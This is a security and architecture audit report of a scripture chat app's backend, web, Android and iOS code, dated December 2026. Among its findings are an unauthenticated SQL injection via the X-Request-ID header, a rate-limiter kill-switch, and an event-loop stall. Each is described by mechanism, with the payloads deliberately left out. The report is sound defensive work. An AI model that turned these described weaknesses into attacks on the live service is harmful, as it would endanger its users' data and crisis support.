# Adversarial Architecture & Risk Audit — December 2026

**Scope:** `api/` (FastAPI), `frontend/` (Next.js), `android/` (Kotlin/Compose), `ios/` (Swift/SwiftUI — new since the baseline), and infra (`docker-compose*`, `deployment/`, `.github/workflows/`, `scripts/`, `k8s/`, docs).
**Method:** Five parallel area scans (one `risk-auditor` subagent each), then hand re-verification by the orchestrator of **every** CRITICAL/HIGH finding against the code at `c7218d6` (= `origin/main`, 2026-12-23). 628 commits have landed since the July baseline. Every `[ROOT CAUSE]` cites a file:line that was read. Severity = blast radius × likelihood.
**Persona:** Cynical Principal Software Architect & Adversarial Project Risk Auditor. Praise is rationed to the load-bearing-strengths list.

**Baseline diffed against:** `docs/audits/2026-07-adversarial-audit.md` (47 findings). The interim `docs/audits/2026-11-11-verified-review.md` (R/D/S/P rows) was used as a second reference but is not an adversarial-audit report and is not in the trend.

> **Security note.** Two findings (O10, O11) are anonymously exploitable today; a third (S10) is an unauthenticated stall. The backend auditor reproduced O10/O11 against a disposable local Postgres. This report describes the mechanism and fix but deliberately omits copy-paste payloads, because the repository is **public** (`gh api … --jq .visibility → public`). Exploit scripts were written to a scratch dir and have been deleted; nothing exploit-shaped was committed. Fix O10/O11 before this report is widely circulated.

---

## Executive summary

The project has grown a fifth platform (iOS) and absorbed a serious November security pass — client-IP trust, history bounds, body caps, endpoint rate limits, a Postgres-backed cross-replica limiter, content-safety-on-by-default, the 503 path, boot-on-DB-failure. Those are real and are marked RESOLVED below.

But the pattern the July audit named has not changed; it has **moved up the stack into the plumbing built to fix the last round**. A tracing comment added for observability is a SQL-injection vector. The cross-replica limiter that closed the fail-open hole is itself a remote kill-switch for all chat. Four of the five clients now share a chat state machine that loses or misfiles the in-flight turn on any mid-stream navigation — the single most reproducible defect class in this audit, independently confirmed on web, Android and iOS. And the safety nets increasingly report green while not working: CI's required pre-commit check silently skips every security hook, the documented rollback does nothing, the "every 5 minutes" monitors run roughly every 7 hours, and the audit trend itself has been discarded since July.

### Top 5 risks (blast radius × likelihood)

1. **Unauthenticated SQL injection via the `X-Request-ID` header** (`O10`). The single-pass `*/` strip is bypassable; a crafted id appends a data-modifying CTE to every statement, and the app connects as the DB admin login. CRITICAL, NEW.
2. **Any client can fail all chat closed** (`O11`). `require_rate_limit` reads an unvalidated `session_id` from the raw body; a handful of malformed values per 30 s trip the shared Postgres-store breaker and every chat + in-stream crisis card on the replica returns 429. CRITICAL, NEW.
3. **The chat state machine loses the in-flight turn on mid-stream navigation**, across three clients: web overwrites the *other* conversation's saved history (`E18`), Android's Room collector erases the streaming turn (`E14`), iOS orphans messages when the open chat is deleted (`E19`). HIGH ×3, NEW.
4. **A crisis message can be answered by the rate limiter with no helpline** (`E21`). The lifetime/length limits run before any safety stage and have no crisis exemption; message 11 of a worsening conversation gets the "enjoy God's creation" farewell. HIGH, NEW, safety.
5. **Safety nets that report green while blind**: CI's required check skips Bandit/detect-secrets/shellcheck/yamllint/markdownlint (`D8`); the `skip_build + image_tag` rollback never applies the requested tag (`O13`); scheduled prod monitors run ~every 7 h, and drift is red 67/100 runs (`O15`). HIGH ×3, NEW.

**Finding counts (machine-verified by `tools/audit-metrics/`):** 65 open — **2 CRITICAL · 22 HIGH · 25 MEDIUM · 16 LOW**; 32 NEW, 33 STILL OPEN. Weighted risk score **196**, up from July's 149 (▲47). The resolved-since-July items are listed narratively below; they are not counted in the open totals. The HIGH count rose because a new platform (iOS) and the deploy/monitoring plumbing added since July each contributed realistic production-failure findings.

---

## Load-bearing strengths (do not break these while refactoring)

- **The shared candidate-pool CTE** (`api/scripture/repository.py` `_candidate_pool_cte`) is now the common path for semantic, hybrid and passage search, so the public search endpoint finally uses the HNSW index instead of the full scan the July audit flagged (S2 RESOLVED). This is the pattern; don't regress it.
- **Client-IP trust is now correct** (`api/utils/client_ip.py:81-131`): the forwarded chain is walked from the right against trusted CIDRs, closing the spoofable-leftmost hole (Nov R1/R2). The November security round genuinely landed.
- **Stream recovery is well-built on every client**: `chat/finalize` plus tolerant SSE decoding reconstruct a truncated reply (`api/routes/chat.py`, Android `ChatViewModel.onCompletion`, iOS `ChatViewModel.recoverCompletion`, web `streamMessage`). The crisis-card payload degrades lossily to a heading + local emergency number rather than disappearing.
- **Markdown is rendered safely on web** (`frontend/src/components/ChatMessage.tsx:267-279`): no `rehype-raw`, `javascript:` URLs are neutralised, verified by rendering raw `<img onerror>` and a `javascript:` link.
- **Migrations run before rollout and fail loud** (`azure-deploy.yml` `run-migrations` → `deploy` gate; change detection in `scripts/deploy_base.py`; `concurrency.cancel-in-progress: false` protects in-flight DDL). The deploy pipeline's *ordering* is sound even where individual safety nets (O13) are not.
- **Explicit, tested Room migrations on Android** (`DatabaseModule.provideDatabase`, `MigrationV1ToV2Test`, `MigrationV2ToV3Test`) and **backup/transfer both disabled** (`AndroidManifest.xml` `allowBackup="false"`, `data_extraction_rules.xml`) — the July E4 crash-loop is defused (but see E4 residual, and iOS O18 where this discipline was *not* mirrored).

---

## 1. ARCHITECTURAL DEBT

### A1 — The verse parser still exists three times (now four platforms)
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Maintainability / Correctness (i18n)
- **[THE ROOT CAUSE]:** The literal grammar fragments and book map are now generated and CI-checked (`frontend/src/lib/versePatterns.ts:19-27`, `tests/fixtures/verse_grammar.json`, `scripts/generate_localized_book_map.py --check`) and a shared corpus exists (BITB-059) — real progress. But the regex *alternation and linkify logic* is still hand-written per platform: `api/utils/verse_parser.py` (985 lines), `versePatterns.ts:250-316`, Android `ChatMessageItem.kt` `buildVerseRefRegex`/`injectVerseLinks`. The server-authoritative `citations` spans path exists (`verse_parser.py:941` `extract_citation_spans`, web `citationSpans.ts` `linkifyWithCitations`) but **its flag is off in every deployed config**: `frontend/src/lib/featureFlags.ts:8` default off, no build-arg in `frontend/Dockerfile` or `azure-deploy.yml`, so the README's "kill switch" is inert in built images. Android and iOS are not clients of it at all.
- **[FAILURE SCENARIO]:** The server-side contract that would retire the client parsers is built, proven on web, and shipped dark. Meanwhile a fix to a CJK or RTL citation edge case still has to land in three hand-written regexes; the one that is forgotten gives dead verse links for a locale nobody on the team reads.
- **[REFACTOR ACTION]:** Turn the citation-spans flag on (bake the build-arg into the frontend image), make Android/iOS consume `citations`, then delete the client alternation logic. The generator already proves this is tractable.
- **[STATUS]:** STILL OPEN (partly fixed; BITB-059/086/108/109 in progress)

### A2 — `ChatIsland.tsx`: the web monolith keeps growing
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Maintainability
- **[THE ROOT CAUSE]:** `frontend/src/app/[locale]/ChatIsland.tsx` is **1,866 lines** (1,357 in July, 1,704 in November); `submitMessage` alone spans ~547–1022. It owns chat state, the SSE consumer, verse filtering, church-finder, language switching, feedback, translation, mobile panels and splash.
- **[FAILURE SCENARIO]:** Every feature conflicts here; the reproducible E18 data-loss bug lives in this file precisely because the stream state machine and the navigation handlers are tangled in one component with index-keyed messages.
- **[REFACTOR ACTION]:** Extract a `useChatStream` reducer hook; give messages stable ids (this also fixes E18). Mechanical, high payoff.
- **[STATUS]:** STILL OPEN (worse)

### A3 — `ChatViewModel.kt`: the Android god-object keeps growing
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Maintainability
- **[THE ROOT CAUSE]:** `android/.../viewmodels/ChatViewModel.kt` is **1,853 lines** (1,214 July, 1,644 Nov) with a **27-field** `ChatUiState` (was 23) and a 16-dependency constructor.
- **[FAILURE SCENARIO]:** Same as A2, worse because the ViewModel is also the rotation/process-death survival boundary — the N-series Android bugs (E14/E15/E16) all live in `sendMessage`/`onCompletion`/`loadConversation` in this file.
- **[REFACTOR ACTION]:** Split by feature (chat / settings / church) sharing scoped state holders; decompose the 27-field UiState along the same seams. E14 is the best first cut.
- **[STATUS]:** STILL OPEN (worse)

### A4 — Duplicated request plumbing in `api.ts`
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Maintainability / Correctness
- **[THE ROOT CAUSE]:** `frontend/src/lib/api.ts` is 1,174 lines with three parallel request paths — `sendMessage` (556), `finalizeMessage` (729), `streamMessage` (783). The Turnstile-retry body is duplicated and 422 is handled only in the streaming path.
- **[FAILURE SCENARIO]:** A new error status added to one path silently returns a generic error in another, exactly as the 422 divergence already shows.
- **[REFACTOR ACTION]:** One `apiFetch` core consumed by all three paths.
- **[STATUS]:** STILL OPEN

### A9 — Commit on every GET
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Correctness / Performance
- **[THE ROOT CAUSE]:** `api/scripture/database.py:218` — `get_db_session` commits unconditionally on every request, reads included. This also *widens O10*: an injected data-modifying CTE on a `GET` is committed by this dependency.
- **[FAILURE SCENARIO]:** A read endpoint fails with "transaction is aborted" errors unrelated to its own query; worse, write side-effects smuggled onto a read path are durably committed.
- **[REFACTOR ACTION]:** Commit only where writes happen; no-commit session dependency for read paths.
- **[STATUS]:** STILL OPEN

### A11 — iOS `perform()` + four hand-maintained message copies; `ChatScreen.swift` monolith
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Maintainability
- **[THE ROOT CAUSE]:** `ios/App/VoxQuieta/Presentation/ViewModels/ChatViewModel.swift` `perform()` is ~290 lines (`:240-533`) with 13 mutable locals; the assistant message is rebuilt by hand in `updateMessage`, `persist` and two 12-argument `saveAbandoned` calls. `ChatScreen.swift` is 943 lines (sheets, tour, list, input bar in one file).
- **[FAILURE SCENARIO]:** A new message field added to one of the four hand-built copies vanishes only when the user switches threads mid-stream — the iOS shape of the same class as E14/E18.
- **[REFACTOR ACTION]:** Accumulate into one `ChatMessage` draft and persist that; split `MessageList`/`InputBar`/tour into files.
- **[STATUS]:** NEW (iOS did not exist at baseline)

### A5 — Cosmetic DI in the provider factory; `openai` embedding literal
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Maintainability / Testability
- **[THE ROOT CAUSE]:** `api/providers/factory.py:163-172` are `@lru_cache` singletons over module-level `settings`, ignoring injected `Settings`. The LLM `openai` literal is gone (`config.py:122`) but the **embedding** literal still allows `openai` (`config.py:161`) which the factory rejects (`factory.py:154-157`).
- **[FAILURE SCENARIO]:** A test overrides settings and is ignored; an operator sets `EMBEDDING_PROVIDER=openai` (schema said OK) and the app dies at first embedding call.
- **[REFACTOR ACTION]:** Pass `Settings` as a real parameter; remove `openai` from the embedding literal until it exists.
- **[STATUS]:** STILL OPEN (partly fixed)

### A6 — Circuit breaker with side-effecting read and thread lock in an async app
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Reliability
- **[THE ROOT CAUSE]:** `api/utils/circuit_breaker.py` now has an opt-in `single_probe`, but it is used only at `llama_guard.py:144`; the `threading.Lock` and the duplicated OpenRouter stream/non-stream fallback dance remain.
- **[FAILURE SCENARIO]:** During recovery, concurrent coroutines all read the half-open breaker as closed and stampede the still-sick upstream.
- **[REFACTOR ACTION]:** Make `is_open()` pure; `asyncio.Lock`-guarded probe acquire; extract one shared fallback loop.
- **[STATUS]:** STILL OPEN (partly fixed)

### A8 — Client/server contracts as magic numbers and error-string grep
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Correctness
- **[THE ROOT CAUSE]:** Android limits now seed from `/config` (good), but compiled fallbacks remain (`ChatViewModel.kt` `MAX_INTERACTIONS=10`, `MAX_MESSAGE_LENGTH=500`) and errors are still classified by substring-matching `errorBody` for `session_lifetime_limit`/`content_blocked` (the strings do exist server-side, `api/utils/security.py:241,419`).
- **[FAILURE SCENARIO]:** A backend error-code rename silently falls through to the generic message on Android.
- **[REFACTOR ACTION]:** Machine-readable `code` fields end-to-end.
- **[STATUS]:** STILL OPEN (partly fixed)

### A10 — Dead code and committed cruft
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Maintainability
- **[THE ROOT CAUSE]:** `AGENTS*.old` are gone, but `scripts/load_bible.py.backup` and `frontend/src/components/ChapterModal.test.tsx.backup` are still tracked; five `api.ts` exports (`sendMessage`, `searchScripture:960`, `getVerse:985`, `getVerseContext:1044`, `checkHealth:1064`) have no non-test callers; Android `injectVerseQuoteHighlights` (`ChatMessageItem.kt:507`) is a called no-op and `resolveResumeConversationId` (`ChatViewModel.kt:1243`) has no production caller.
- **[FAILURE SCENARIO]:** Every refactor taxes the unused code; newcomers copy the dead `sendMessage` instead of `streamMessage`.
- **[REFACTOR ACTION]:** One deletion PR; `.gitignore` + pre-commit deny for `*.backup`/`*.old`.
- **[STATUS]:** STILL OPEN (partly fixed)

---

## 2. EDGE-CASE FAILURES

### E14 — Android: the Room collector overwrites the in-flight turn in any reopened conversation
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Reliability / Safety
- **[THE ROOT CAUSE]:** `loadConversation` replaces the whole list on every Room emission (`ChatViewModel.kt:1218,1231`: `repository.observeMessages(id).collect { messages -> _uiState.update { it.copy(messages = messages, …) } }`). `sendMessage` adds an **unsaved** assistant placeholder, then persists the user row (`:771`), which re-emits the flow *without* the placeholder; every later `assistantId`-keyed update then matches nothing.
- **[FAILURE SCENARIO]:** Open a chat from history and send: no streamed text (only the finished answer appears); a stream that fails with no content finds no message to mark, so there is no inline error or Retry; a crisis card on the placeholder is not shown while streaming and is lost if the turn errors. `toEntity` also drops `messageId`/`versesCited`/`followUps`/`model`, so feedback later returns early ("no backend message_id").
- **[REFACTOR ACTION]:** One source of truth — persist the placeholder and stream into it, or merge Room rows with the in-flight turn by id; add a test with a mutable Room flow.
- **[STATUS]:** NEW

### E15 — Android: an `error` event before any text yields an empty, "successful" answer
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Reliability / UX
- **[THE ROOT CAUSE]:** `ChatViewModel.kt:1128` sets `sawErrorEvent=true; return@collect`; `onCompletion` (`:937,944`) only recovers via finalize when `accumulatedContent.isNotBlank()`. With blank content it falls through and builds a normal assistant message with `content=""`, saves it, and increments `interactionCount`. `errorCode`/`errorMessage` are never read. The server returns HTTP 200 + an `error` event on `AllModelsExhaustedError` (`api/routes/chat.py:197-205`), and exhaustion usually precedes the first token.
- **[FAILURE SCENARIO]:** During an LLM outage the user gets a blank bubble, no explanation, no Retry, and loses one of their 10 messages.
- **[REFACTOR ACTION]:** Route a blank-content `error`/EOF to the error path, map `upstream_unavailable` to its own string, do not count the turn.
- **[STATUS]:** NEW

### E16 — Android: deleting history leaves a live thread that silently never saves again
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Data loss / Privacy
- **[THE ROOT CAUSE]:** The Settings screen uses its **own** `ChatViewModel` (`hiltViewModel()` is scoped to the back-stack entry — `SettingsScreen.kt:108`, confirmed: `MainActivity.kt` navigates `settings` as a separate destination), and clears via `clearAllConversations()` on that instance. The chat screen's ViewModel still holds `currentConversationId`; `ensureConversation` (`:1196`) returns it, and `MessageDao.upsertIfConversationExists` (`MessageDao.kt:31`) silently skips the insert when the parent is gone.
- **[FAILURE SCENARIO]:** User clears history, goes Back, still sees the thread; new messages reuse the deleted id and are dropped with no signal — yet the "deleted" text is still sent to the server as `conversation_history`.
- **[REFACTOR ACTION]:** Have the chat ViewModel observe its conversation's existence and reset when it disappears; cancel the collector on clear/switch.
- **[STATUS]:** NEW

### E17 — Turnstile has no recovery from a failed script load (Android + iOS)
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Reliability
- **[THE ROOT CAUSE]:** Both clients only reload the widget on an `error` callback. Android: `TurnstileWebView.kt` reloads only inside `hasError.collectLatest { if (!hasError) return@collectLatest … }`, with `WebViewClient()` handling no load errors. iOS: `TurnstileHost.swift` `scheduleRecovery` fires only on the `error` event (`:56-73`), and `TurnstileHTML.swift:24` loads `api.js` with no `onerror`. If the script never loads (offline launch, captive portal, WebKit content-process death after backgrounding on iOS), `onTurnstileLoad` never runs, no `error` fires, and nothing reloads.
- **[FAILURE SCENARIO]:** App opened offline; network returns; every POST still goes token-less. With Turnstile on in prod (`deployment/terraform.tfvars:172`), each send waits ~5 s + ~8 s then shows a verification error until the process is force-quit. Confirmed there is no `navigationDelegate`/`webViewWebContentProcessDidTerminate`/`NetworkMonitor` hook on iOS and no load-error path on Android.
- **[REFACTOR ACTION]:** Reload on connectivity-regained, on foreground, and on a no-token timeout; handle content-process termination; reset the recovery counter.
- **[STATUS]:** NEW

### E18 — Web: switching chats mid-stream overwrites the other conversation's saved history
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Reliability / Data loss
- **[THE ROOT CAUSE]:** `ChatIsland.tsx` `handleSelectConversation` (`:1081`) and `handleNewChat` (`:1060`) never abort the in-flight stream (the unmount abort at `:179` does not apply to an in-component switch). Stream updates target a captured positional index (`:597` `assistantMessageIndex = prev.length`), and the autosave effect (`:381-402`) persists `messages` under the *current* `conversationId` whenever `!isLoading`.
- **[FAILURE SCENARIO]:** User waits on a slow answer, opens a past chat to reread; the streamed tokens continue writing into the newly-opened conversation's array and the autosave effect persists that corrupted thread under the opened chat's id, retitling it. The original answer is never saved. The frontend auditor reproduced this in a jsdom test with fake-indexeddb. This is the concrete, now-HIGH consequence of July **E12** (rated LOW then).
- **[REFACTOR ACTION]:** Abort the controller in both handlers and `handleNewSession`; give each message a stable id matched together with the conversation id.
- **[STATUS]:** NEW (escalation of E12)

### E19 — iOS: deleting the open conversation orphans all later messages
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Privacy / Data integrity
- **[THE ROOT CAUSE]:** `ConversationsViewModel.delete` (`:19-22`) deletes only from the store; `ChatViewModel` keeps `messages`/`currentConversationId`, `ensureConversation` (`:721`) returns the dead id, and `SwiftDataConversationStore.save` (`ConversationStore.swift:99-119`) inserts without checking the conversation exists. Confirmed nothing in `ConversationsView`/`ChatScreen`/`ChatShellModel` calls `startNewChat` on delete, and there is no cascade.
- **[FAILURE SCENARIO]:** User swipe-deletes a painful conversation, taps Done, still sees it; further messages save under the deleted id, never appear in the list (so can't be deleted in-app), and go into device backups (see O18).
- **[REFACTOR ACTION]:** When the deleted id is current, `startNewChat()`; have `save` refuse an unknown conversation; purge orphans at launch; add the test.
- **[STATUS]:** NEW

### E20 — Web: blocked `localStorage` replaces the whole app with the global error page
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Reliability
- **[THE ROOT CAUSE]:** `app/[locale]/providers.tsx:111,121` and `WhatsNewModal.tsx:52,57,75` read/write `localStorage` bare. `Providers` sits *above* `<ErrorBoundary>` (`layout.tsx:135-143`), so the only catch is `global-error.tsx`. The November review marked E8 fixed after checking only `ChatIsland`. Reproduced by the frontend auditor with a throwing getter.
- **[FAILURE SCENARIO]:** A user who blocks site data, or a webview with DOM storage off, sees the splash then an English-only "Something went wrong"; "Try again" crashes again. Small population, total outage.
- **[REFACTOR ACTION]:** One `safeStorage` helper used everywhere; lint rule banning bare `localStorage`.
- **[STATUS]:** STILL OPEN (July E8, reopened — only partially fixed)

### E21 — A crisis message can be rejected by the rate/length limit before any safety stage
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Safety
- **[THE ROOT CAUSE]:** `require_rate_limit` (`api/utils/security.py:233-243`) raises 429 `session_lifetime_limit` as a route dependency, before `ChatService` and thus before `_check_content_safety` and the crisis card. There is no crisis exemption (the `_CRISIS_BYPASS_VIOLATIONS` carve-out at `:373` applies only to the cosmetic *content filter*, not to limits or the 500-char `max_length`). The web client shows `sessionLimitMessage` ("…step outside and enjoy God's creation 🌳", `messages/en.json:136`) and disables input; `crisis_resources` only ever arrives as a stream event, which never starts on a 429.
- **[FAILURE SCENARIO]:** The 11th message of a long, worsening conversation is "I want to end my life" and the user gets the farewell screen — no 112, no helpline — on every client.
- **[REFACTOR ACTION]:** Run the local keyword crisis check when the cap/length rejects and attach the crisis payload to the 429/422 (or let crisis wording bypass the lifetime cap); as defence in depth, render a static helpline on the 429/403/offline bubbles in every client.
- **[STATUS]:** NEW

### E4 — Room destructive-fallback still armed behind the tested migrations
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Reliability (mobile data loss)
- **[THE ROOT CAUSE]:** DB is `version = 3` with `MIGRATION_1_2`/`MIGRATION_2_3` registered and tested (July crash-loop defused), but `fallbackToDestructiveMigration()` remains and only `app/schemas/.../1.json` is committed (no 2 or 3).
- **[FAILURE SCENARIO]:** A forgotten future migration **silently wipes** every user's pastoral history instead of failing loudly.
- **[REFACTOR ACTION]:** Export and commit schemas 2 and 3; decide the destructive-fallback policy explicitly; keep the `MigrationTestHelper` harness.
- **[STATUS]:** STILL OPEN (July E4 partly fixed)

### E5 — Retry helper used against its own contract (same session)
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Reliability
- **[THE ROOT CAUSE]:** `api/utils/db_retry.py` documents a fresh session per attempt; `chat/service.py:1414,1755,1768` and `feedback/repository.py:66,101` retry on the same request-scoped session. The backend auditor reproduced `PendingRollbackError` on attempt 2 after killing the backend.
- **[FAILURE SCENARIO]:** A dropped connection mid-operation yields a verse-less answer or a failed feedback save, with a more confusing error than the original.
- **[REFACTOR ACTION]:** Give the retry wrapper a session *factory*; `feedback/blocked_samples.py` already shows the correct pattern.
- **[STATUS]:** STILL OPEN

### E22 — iOS: the reply and its crisis card are saved only when the stream ends
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Reliability / Safety
- **[THE ROOT CAUSE]:** The user message is saved at once (`ChatViewModel.swift:265`) but the reply only after stream + finalize (`:491-509`), with no background-task assertion; a mid-stream reselect of the same thread on iPad cancels and reloads before the partial saves (`ChatShellModel.swift:77-81` → `loadConversation` always bumps generation).
- **[FAILURE SCENARIO]:** iOS kills a suspended app mid-answer: the question survives, the answer and the crisis card are gone despite the comment "the card must never be lost" (`:472`).
- **[REFACTOR ACTION]:** Persist the crisis card on arrival and the partial reply when the scene goes inactive; return early in `loadConversation` when `id == currentConversationId`.
- **[STATUS]:** NEW

### E11 — Migration runner: checksums computed, never compared; duplicate version prefixes
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Reliability (schema drift)
- **[THE ROOT CAUSE]:** `scripts/migrations/run_migrations.py:226-229` records a SHA-256 and skips already-applied versions by name only; duplicate `002_`/`003_` prefixes remain; empty SQL files record as applied. Alembic did **not** replace it — both run (`azure-deploy.yml` runs the legacy runner then `alembic upgrade head`).
- **[FAILURE SCENARIO]:** Someone edits an applied migration to fix it for fresh environments; prod and new environments silently diverge and the checksum that would catch it is never read.
- **[REFACTOR ACTION]:** Verify checksums every run; enforce unique prefixes in CI; retire the legacy runner now that Alembic is the system of record.
- **[STATUS]:** STILL OPEN

### E9 — English-only safe-filter heuristic in an 11-language product
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Correctness (safety UX)
- **[THE ROOT CAUSE]:** `api/chat/service.py:931` still matches the English string "Not from the Bible"; now only a log warning, so blast radius is reduced.
- **[FAILURE SCENARIO]:** The Italian "Non proviene dalla Bibbia…" is not recognised; observability of the off-topic case is English-only.
- **[REFACTOR ACTION]:** Language-independent sentinel token from the prompt.
- **[STATUS]:** STILL OPEN

### E10 — Android two-store language state
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Correctness
- **[THE ROOT CAUSE]:** The session reset is now mutex-guarded and `NonCancellable`, but `LanguagePreferences.kt` still reads the initial value from SharedPreferences and the flow from DataStore; the mutex is per-ViewModel-instance and there are several instances.
- **[FAILURE SCENARIO]:** A write-path interleave opens the app in the wrong language.
- **[REFACTOR ACTION]:** Single DataStore store, one synchronous initial read.
- **[STATUS]:** STILL OPEN (partly fixed)

### E12 — Mutable closure index inside React state updaters
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Correctness
- **[THE ROOT CAUSE]:** `ChatIsland.tsx:572,597` assign `assistantMessageIndex` inside `setMessages` updaters, read by later updaters; also `Math.random`/`setState` inside the `setInteractionCount` updater (~915-935). Now escalated to HIGH in its navigation form (E18).
- **[FAILURE SCENARIO]:** StrictMode double-invoke or batched re-exec skews the index; streamed tokens append to the wrong message.
- **[REFACTOR ACTION]:** Stable message id, pure updaters.
- **[STATUS]:** STILL OPEN

### E13 — Large verse regex: ReDoS surface reduced, quadratic cases remain
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Reliability (ReDoS)
- **[THE ROOT CAUSE]:** The connector blow-up is gone (32k chars → 0.8 ms, timed in node by the frontend auditor), but quadratic cases remain: unbroken Han 8k = 1.3 s / 32k = 20 s; digit run 32k = 3.6 s. Realistic punctuated text in all 11 languages at 2k chars is <1 ms. Likely the connector branch `[\p{L}\p{M}]{2,}` not excluding Han.
- **[FAILURE SCENARIO]:** A pathological (not realistic) LLM output freezes the tab mid-stream. Also the backend copy feeds S10.
- **[REFACTOR ACTION]:** Exclude Han from the connector branch; two-stage candidate-scan-then-validate (also the A1 single spec).
- **[STATUS]:** STILL OPEN (partly fixed)

---

## 3. SCALABILITY BOTTLENECKS

### S9 — A DB connection is held for the entire LLM stream
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Scalability / Reliability
- **[THE ROOT CAUSE]:** `ChatService` receives the request-scoped session (`routes/chat.py` `db: DbSession`). Retrieval opens a transaction, nothing closes it, and generation then runs `async for token in self.llm.chat_stream(` (`chat/service.py:2158`) while the commit is deferred to dependency exit (`database.py:218`). FastAPI keeps yield-dependencies open across the stream. Pool is 10 + 10 (`config.py`), prod backend is 0.5 vCPU × ≤2 replicas.
- **[FAILURE SCENARIO]:** ~20 concurrent generations exhaust a replica's pool; further requests wait `pool_timeout` (30 s), and `/health/ready` draws from the same pool on a 3 s budget so busy replicas flap not-ready. Pool-timeout errors in the limiter path also feed the O11 breaker, so saturation can escalate to blanket 429s. Reproduced with stubbed search/LLM at pool size 2: both connections checked out during generation; the third request fell back and answered without scripture.
- **[REFACTOR ACTION]:** Retrieve in a short `async with` session, close it before calling the LLM; open fresh short sessions for grounding and tracking.
- **[STATUS]:** NEW (extends July S5)

### S10 — `/chat/finalize` lets anonymous text stall the event loop
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Reliability / Cost
- **[THE ROOT CAUSE]:** `chat_finalize` (`routes/chat.py:231-262`) has an IP-only limit and a content filter on `message` but **no Turnstile**, and accepts 8000 chars of `assistant_text` ground synchronously through the quadratic `extract_inline_quotes` → `_find_adjacent_reference` (`utils/verse_parser.py:584-620`). The content filter never inspects `assistant_text`.
- **[FAILURE SCENARIO]:** Reproduced without a token: 8000 quote characters blocked the event loop ~1.9–2.4 s (0.3 s at 2000), and a crafted payload drove 604 sequential verse lookups from one request. On a 0.5-vCPU replica at 10/min/IP (IPv6 rotation is free), a few addresses stall every stream and threaten the 5 s liveness probe.
- **[REFACTOR ACTION]:** Cap quotes and references per request; batch the verse query; window the adjacent-reference search; require the message-id of a real streamed turn.
- **[STATUS]:** NEW

### S4 — Per-token re-render *and remount* of every assistant message (web)
- **[SEVERITY]:** HIGH
- **[RISK PROFILE]:** Performance (client)
- **[THE ROOT CAUSE]:** `ChatMessage.tsx:272` passes an inline `components={{ p: …, li: …, … }}` object of fresh function identities on every render, so React remounts the markdown subtree each token; `ChatMessage` is not memoized and each chunk calls `setMessages` on the whole list (`ChatIsland.tsx`); `key={index}` at `:1393`; `relevantVerses` appended without dedupe (~813). Reproduced: identical content produced different `<p>`/`<li>` DOM nodes.
- **[FAILURE SCENARIO]:** Long chat on a mid-range phone: streaming stutters, text the user selected in an earlier answer is dropped every token, and linkify + markdown parse re-run for every message each token.
- **[REFACTOR ACTION]:** Hoist `components` to a module constant, `onVerseClick` via context, `React.memo` on content/citations/id.
- **[STATUS]:** STILL OPEN (July S4, worse — remount cause newly identified)

### S5 — The whole product still balances on one small, public database
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Scalability / Reliability
- **[THE ROOT CAUSE]:** `deployment/main.tf:435` single `B_Standard_B2s` (2 vCPU / 4 GB), no HA, serving vector search for all translations plus app traffic at ≤2 replicas.
- **[FAILURE SCENARIO]:** A burst of concurrent multilingual HNSW queries evicts index pages and the box thrashes; no replica to fail to. (S2 is fixed, which buys headroom, so this is MEDIUM not HIGH now.)
- **[REFACTOR ACTION]:** `pg_prewarm` hot indexes; write down the P95 at which B2s is abandoned; dropping the dead indexes (O16/BITB-228) buys the most per euro.
- **[STATUS]:** STILL OPEN

### S6 — `runBlocking` in the hot path (Android)
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Performance (mobile)
- **[THE ROOT CAUSE]:** `TurnstileInterceptor.kt:93,105` `runBlocking { withTimeoutOrNull(5s/8s) }` parks OkHttp worker threads; `ChatViewModel.kt:276` `runBlocking` on the main thread at ViewModel construction on a cold DataStore read, now once per instance.
- **[FAILURE SCENARIO]:** Slow Turnstile widget queues all network I/O behind token waits; the main-thread `runBlocking` is a startup-ANR candidate on slow storage.
- **[REFACTOR ACTION]:** Suspend token acquisition in an Authenticator layer; load theme async with a default frame.
- **[STATUS]:** STILL OPEN

### S11 — iOS: every token re-derives the whole chat and auto-scrolls
- **[SEVERITY]:** MEDIUM
- **[RISK PROFILE]:** Performance / UX
- **[THE ROOT CAUSE]:** Each token mutates `messages`; the list recomputes `plainText` per row (`ChatScreen.swift:654-670`), derives `versesPanel` over all messages twice (`:532,596`), reruns citation/quote/bold scans per bubble (`MessageBubble.swift:112-130`), and scrolls to bottom on every content change (`:713-715`).
- **[FAILURE SCENARIO]:** Long chats stutter while streaming; a user scrolling up to reread is yanked down on every token.
- **[REFACTOR ACTION]:** Cache rendered text per message; throttle stream updates; auto-scroll only when already at the bottom.
- **[STATUS]:** NEW

### S7 — Extra round-trips
- **[SEVERITY]:** LOW
- **[RISK PROFILE]:** Performance
- **[THE ROOT CAUSE]:** Hybrid search now uses a stored tsvector (good) but still ranks then hydrates in two queries; web `isVerseReferenced` is O(verses × refs) in a render-path memo (`verseExtraction.ts:218-275`).
